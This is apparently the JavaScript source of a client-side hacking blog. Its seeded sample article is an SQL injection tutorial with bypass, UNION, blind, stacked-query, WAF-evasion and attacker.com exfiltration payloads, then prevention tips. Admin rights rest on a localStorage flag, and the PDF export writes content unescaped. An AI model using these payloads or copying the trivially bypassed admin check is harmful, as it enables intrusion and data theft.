// Article CRUD Operations
const STORAGE_KEY = 'pegasus_articles';
const ADMIN_KEY = 'pegasus_admin';
const BOOKMARKS_KEY = 'pegasus_bookmarks';
const SETTINGS_KEY = 'pegasus_settings';
const VIEWS_KEY = 'pegasus_views';
const LANGUAGE_KEY = 'pegasus_language';

// Default settings
const DEFAULT_SETTINGS = {
    theme: 'dark',
    language: 'en',
    terminalMode: false
};

// Admin Authentication
function isAdmin() {
    return localStorage.getItem(ADMIN_KEY) === 'true';
}

function toggleAdmin() {
    const currentState = isAdmin();
    localStorage.setItem(ADMIN_KEY, !currentState);
    const adminLink = document.getElementById('admin-link');
    if (adminLink) {
        adminLink.style.display = !currentState ? 'inline-block' : 'none';
    }
    return !currentState;
}

// Initialize settings
function initializeSettings() {
    if (!localStorage.getItem(SETTINGS_KEY)) {
        localStorage.setItem(SETTINGS_KEY, JSON.stringify(DEFAULT_SETTINGS));
    }
    applySettings();
}

// Apply settings to the UI
function applySettings() {
    const settings = JSON.parse(localStorage.getItem(SETTINGS_KEY) || JSON.stringify(DEFAULT_SETTINGS));
    
    // Apply theme
    document.body.classList.remove('light-mode', 'dark-mode');
    document.body.classList.add(`${settings.theme}-mode`);
    
    // Apply language
    document.documentElement.lang = settings.language;
    
    // Apply terminal mode
    if (settings.terminalMode) {
        document.body.classList.add('terminal-mode');
    } else {
        document.body.classList.remove('terminal-mode');
    }
}

// Toggle theme
function toggleTheme() {
    const settings = JSON.parse(localStorage.getItem(SETTINGS_KEY) || JSON.stringify(DEFAULT_SETTINGS));
    settings.theme = settings.theme === 'dark' ? 'light' : 'dark';
    localStorage.setItem(SETTINGS_KEY, JSON.stringify(settings));
    applySettings();
}

// Toggle terminal mode
function toggleTerminalMode() {
    const settings = JSON.parse(localStorage.getItem(SETTINGS_KEY) || JSON.stringify(DEFAULT_SETTINGS));
    settings.terminalMode = !settings.terminalMode;
    localStorage.setItem(SETTINGS_KEY, JSON.stringify(settings));
    applySettings();
}

// Change language
function changeLanguage(lang) {
    const settings = JSON.parse(localStorage.getItem(SETTINGS_KEY) || JSON.stringify(DEFAULT_SETTINGS));
    settings.language = lang;
    localStorage.setItem(SETTINGS_KEY, JSON.stringify(settings));
    applySettings();
    loadTranslations(lang);
}

// Initialize dummy article if none exists
function initializeDummyArticle() {
    const articles = getAllArticles();
    if (articles.length === 0) {
        const dummyArticle = {
            id: 'sql-injection-poc',
            slug: 'sql-injection-poc',
            title: 'SQL Injection POC: Advanced Techniques & Prevention',
            content: `# SQL Injection POC: Advanced Techniques & Prevention

## Introduction
SQL Injection (SQLi) remains one of the most critical web application vulnerabilities. This article demonstrates advanced SQL injection techniques with practical examples and POC (Proof of Concept) code snippets.

## 1. Basic Authentication Bypass
\`\`\`sql
-- Original Query
SELECT * FROM users WHERE username = '$username' AND password = '$password'

-- POC: Basic Authentication Bypass
' OR '1'='1
' OR 1=1--
' OR 1=1#
\`\`\`

## 2. Union-Based Injection
\`\`\`sql
-- POC: Extract User Credentials
' UNION SELECT username,password FROM users--
' UNION SELECT table_name,column_name FROM information_schema.columns--

-- POC: Extract Database Version
' UNION SELECT @@version,NULL--
' UNION SELECT database(),user()--
\`\`\`

## 3. Time-Based Injection
\`\`\`sql
-- POC: MySQL Time-Based
' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--

-- POC: PostgreSQL Time-Based
' AND (SELECT pg_sleep(5))--

-- POC: MSSQL Time-Based
' WAITFOR DELAY '0:0:5'--
\`\`\`

## 4. Error-Based Injection
\`\`\`sql
-- POC: MySQL Error-Based
' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(VERSION(),FLOOR(RAND(0)*2))x FROM INFORMATION_SCHEMA.TABLES GROUP BY x)a)--

-- POC: PostgreSQL Error-Based
' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(VERSION(),FLOOR(RAND()*2))x FROM pg_tables GROUP BY x)a)--

-- POC: MSSQL Error-Based
' AND 1=CONVERT(int,(SELECT @@version))--
\`\`\`

## 5. Blind SQL Injection
\`\`\`sql
-- POC: Boolean-Based Blind
' AND 1=1--
' AND 1=2--

-- POC: Time-Based Blind
' AND IF(1=1,SLEEP(5),0)--
' AND IF(1=2,SLEEP(5),0)--
\`\`\`

## 6. Stacked Queries
\`\`\`sql
-- POC: Multiple Statements
'; DROP TABLE users;--
'; INSERT INTO users (username,password) VALUES ('hacker','pwned');--
\`\`\`

## 7. Advanced Techniques

### 7.1 Out-of-Band Data Exfiltration
\`\`\`sql
-- POC: DNS Exfiltration
' UNION SELECT LOAD_FILE(CONCAT('//',(SELECT password FROM users LIMIT 1),'.attacker.com/'))--

-- POC: HTTP Exfiltration
' UNION SELECT 'http://attacker.com/?'||(SELECT password FROM users LIMIT 1)--
\`\`\`

### 7.2 WAF Bypass Techniques
\`\`\`sql
-- POC: Case Variation
' UnIoN SeLeCt 1,2,3--

-- POC: Double Encoding
'%2527 UNION SELECT 1,2,3--

-- POC: Alternative Encoding
'%55%4E%49%4F%4E SELECT 1,2,3--
\`\`\`

## 8. Prevention Techniques

### 8.1 Input Validation
\`\`\`php
// POC: Input Validation
function validateInput($input) {
    return preg_match('/^[a-zA-Z0-9]+$/', $input);
}
\`\`\`

### 8.2 Prepared Statements
\`\`\`php
// POC: Prepared Statement
$stmt = $pdo->prepare("SELECT * FROM users WHERE username = ? AND password = ?");
$stmt->execute([$username, $password]);
\`\`\`

### 8.3 WAF Implementation
\`\`\`php
// POC: WAF Rules
if (preg_match('/(SELECT|UNION|INSERT|UPDATE|DELETE|DROP|--|#)/i', $input)) {
    die('Potential SQL Injection Detected');
}
\`\`\`

## 9. Security Best Practices
1. Always use parameterized queries
2. Implement proper input validation
3. Use WAF (Web Application Firewall)
4. Regular security audits
5. Keep software updated
6. Implement proper error handling
7. Use least privilege principle
8. Encrypt sensitive data

## 10. Testing & Validation
\`\`\`sql
-- POC: Test Query
SELECT * FROM users WHERE username = 'test' AND password = 'test';

-- POC: Validation Query
SELECT COUNT(*) FROM users WHERE username = 'test';
\`\`\`

## Disclaimer
This article is for educational purposes only. Always obtain proper authorization before testing security vulnerabilities. Unauthorized testing of security vulnerabilities is illegal and unethical.

## References
1. OWASP SQL Injection Prevention Cheat Sheet
2. CWE-89: SQL Injection
3. MITRE ATT&CK Framework
4. NIST Cybersecurity Framework`,
            date: new Date().toISOString(),
            publishDate: new Date().toISOString(),
            summary: 'Comprehensive guide to SQL Injection techniques with practical POC examples. Learn about authentication bypass, union-based injection, time-based injection, error-based injection, blind SQL injection, and prevention methods.',
            tags: ['#Hacking', '#Security', '#SQLi', '#POC'],
            category: 'Security',
            password: null,
            isPasswordProtected: false,
            featuredImage: 'https://source.unsplash.com/random/800x400/?hacking,security',
            views: 0,
            isDraft: false,
            language: 'en',
            relatedArticles: []
        };
        articles.push(dummyArticle);
        localStorage.setItem(STORAGE_KEY, JSON.stringify(articles));
    }
}

// Create a new article
function createArticle(article) {
    if (!isAdmin()) {
        console.error('Unauthorized: Admin access required');
        return null;
    }
    
    const articles = getAllArticles();
    const newArticle = {
        id: generateId(),
        slug: generateSlug(article.title),
        title: article.title,
        content: article.content,
        date: new Date().toISOString(),
        publishDate: article.publishDate || new Date().toISOString(),
        summary: article.content.substring(0, 150) + '...',
        tags: article.tags || [],
        category: article.category || 'Uncategorized',
        password: article.password || null,
        isPasswordProtected: !!article.password,
        featuredImage: article.featuredImage || 'https://source.unsplash.com/random/800x400/?hacking,security',
        views: 0,
        isDraft: article.isDraft || false,
        language: article.language || 'en',
        relatedArticles: []
    };
    
    articles.push(newArticle);
    localStorage.setItem(STORAGE_KEY, JSON.stringify(articles));
    return newArticle;
}

// Read all articles
function getAllArticles() {
    const articles = localStorage.getItem(STORAGE_KEY);
    return articles ? JSON.parse(articles) : [];
}

// Get published articles
function getPublishedArticles() {
    const now = new Date().toISOString();
    return getAllArticles().filter(article => 
        !article.isDraft && 
        new Date(article.publishDate) <= new Date(now)
    );
}

// Get articles by tag
function getArticlesByTag(tag) {
    return getPublishedArticles().filter(article => 
        article.tags.includes(tag)
    );
}

// Get articles by category
function getArticlesByCategory(category) {
    return getPublishedArticles().filter(article => 
        article.category === category
    );
}

// Get articles by language
function getArticlesByLanguage(language) {
    return getPublishedArticles().filter(article => 
        article.language === language
    );
}

// Get articles by date (month/year)
function getArticlesByDate(month, year) {
    return getPublishedArticles().filter(article => {
        const date = new Date(article.publishDate);
        return date.getMonth() === month && date.getFullYear() === year;
    });
}

// Search articles
function searchArticles(query) {
    query = query.toLowerCase();
    return getPublishedArticles().filter(article => 
        article.title.toLowerCase().includes(query) || 
        article.content.toLowerCase().includes(query) ||
        article.tags.some(tag => tag.toLowerCase().includes(query)) ||
        article.category.toLowerCase().includes(query)
    );
}

// Get related articles
function getRelatedArticles(articleId, limit = 3) {
    const article = getArticle(articleId);
    if (!article) return [];
    
    const allArticles = getPublishedArticles().filter(a => a.id !== articleId);
    
    // Find articles with same tags or category
    const related = allArticles.filter(a => 
        a.tags.some(tag => article.tags.includes(tag)) || 
        a.category === article.category
    );
    
    // Sort by views (most viewed first)
    related.sort((a, b) => getArticleViews(b.id) - getArticleViews(a.id));
    
    return related.slice(0, limit);
}

// Read single article by id or slug
function getArticle(identifier) {
    const articles = getAllArticles();
    return articles.find(article => 
        article.id === identifier || article.slug === identifier
    );
}

// Update an article
function updateArticle(id, updatedArticle) {
    if (!isAdmin()) {
        console.error('Unauthorized: Admin access required');
        return null;
    }
    
    const articles = getAllArticles();
    const index = articles.findIndex(article => article.id === id);
    
    if (index !== -1) {
        articles[index] = {
            ...articles[index],
            ...updatedArticle,
            slug: generateSlug(updatedArticle.title),
            date: new Date().toISOString(),
            summary: updatedArticle.content.substring(0, 150) + '...',
            isPasswordProtected: !!updatedArticle.password
        };
        
        localStorage.setItem(STORAGE_KEY, JSON.stringify(articles));
        return articles[index];
    }
    return null;
}

// Delete an article
function deleteArticle(id) {
    if (!isAdmin()) {
        console.error('Unauthorized: Admin access required');
        return;
    }
    
    const articles = getAllArticles();
    const filteredArticles = articles.filter(article => article.id !== id);
    localStorage.setItem(STORAGE_KEY, JSON.stringify(filteredArticles));
}

// Article views
function incrementArticleViews(id) {
    const views = JSON.parse(localStorage.getItem(VIEWS_KEY) || '{}');
    views[id] = (views[id] || 0) + 1;
    localStorage.setItem(VIEWS_KEY, JSON.stringify(views));
}

function getArticleViews(id) {
    const views = JSON.parse(localStorage.getItem(VIEWS_KEY) || '{}');
    return views[id] || 0;
}

// Bookmarks
function toggleBookmark(id) {
    const bookmarks = JSON.parse(localStorage.getItem(BOOKMARKS_KEY) || '[]');
    const index = bookmarks.indexOf(id);
    
    if (index === -1) {
        bookmarks.push(id);
    } else {
        bookmarks.splice(index, 1);
    }
    
    localStorage.setItem(BOOKMARKS_KEY, JSON.stringify(bookmarks));
    return index === -1; // Return true if bookmarked, false if unbookmarked
}

function isBookmarked(id) {
    const bookmarks = JSON.parse(localStorage.getItem(BOOKMARKS_KEY) || '[]');
    return bookmarks.includes(id);
}

function getBookmarkedArticles() {
    const bookmarks = JSON.parse(localStorage.getItem(BOOKMARKS_KEY) || '[]');
    return getAllArticles().filter(article => bookmarks.includes(article.id));
}

// Export to PDF
function exportToPDF(id) {
    const article = getArticle(id);
    if (!article) return;
    
    // Create a new window for printing
    const printWindow = window.open('', '_blank');
    printWindow.document.write(`
        <html>
            <head>
                <title>${article.title}</title>
                <style>
                    body { font-family: Arial, sans-serif; line-height: 1.6; max-width: 800px; margin: 0 auto; padding: 20px; }
                    h1 { color: #333; }
                    pre { background: #f4f4f4; padding: 10px; border-radius: 5px; overflow-x: auto; }
                    code { font-family: monospace; }
                    .meta { color: #666; font-size: 0.9em; margin-bottom: 20px; }
                    .footer { margin-top: 40px; border-top: 1px solid #ddd; padding-top: 20px; font-size: 0.8em; color: #666; }
                </style>
            </head>
            <body>
                <h1>${article.title}</h1>
                <div class="meta">
                    <p>Published: ${new Date(article.publishDate).toLocaleDateString()}</p>
                    <p>Category: ${article.category}</p>
                    <p>Tags: ${article.tags.join(', ')}</p>
                </div>
                <div class="content">
                    ${article.content}
                </div>
                <div class="footer">
                    <p>Exported from Pegasus Hacker</p>
                    <p>© ${new Date().getFullYear()} Pegasus Hacker</p>
                </div>
            </body>
        </html>
    `);
    
    printWindow.document.close();
    printWindow.focus();
    
    // Wait for content to load before printing
    setTimeout(() => {
        printWindow.print();
        printWindow.close();
    }, 500);
}

// Helper Functions
function generateId() {
    return Date.now().toString(36) + Math.random().toString(36).substr(2);
}

function generateSlug(title) {
    return title
        .toLowerCase()
        .replace(/[^a-z0-9]+/g, '-')
        .replace(/(^-|-$)/g, '');
}

// SEO Functions
function updateSEOTags(article) {
    if (!article) return;
    
    // Update title
    document.title = `${article.title} | Pegasus Hacker`;
    
    // Update meta tags
    const metaTags = {
        'description': article.summary,
        'og:title': article.title,
        'og:description': article.summary,
        'og:type': 'article',
        'og:image': article.featuredImage,
        'og:url': `https://sobri3195.github.io/pegasus-hacker/article.html?id=${article.id}`
    };
    
    Object.entries(metaTags).forEach(([property, content]) => {
        let meta = document.querySelector(`meta[property="${property}"]`);
        if (!meta) {
            meta = document.createElement('meta');
            meta.setAttribute('property', property);
            document.head.appendChild(meta);
        }
        meta.setAttribute('content', content);
    });
    
    // Update canonical link
    let canonical = document.querySelector('link[rel="canonical"]');
    if (!canonical) {
        canonical = document.createElement('link');
        canonical.setAttribute('rel', 'canonical');
        document.head.appendChild(canonical);
    }
    canonical.setAttribute('href', metaTags['og:url']);
}

// Initialize dummy article and settings on load
document.addEventListener('DOMContentLoaded', () => {
    initializeDummyArticle();
    initializeSettings();
}); 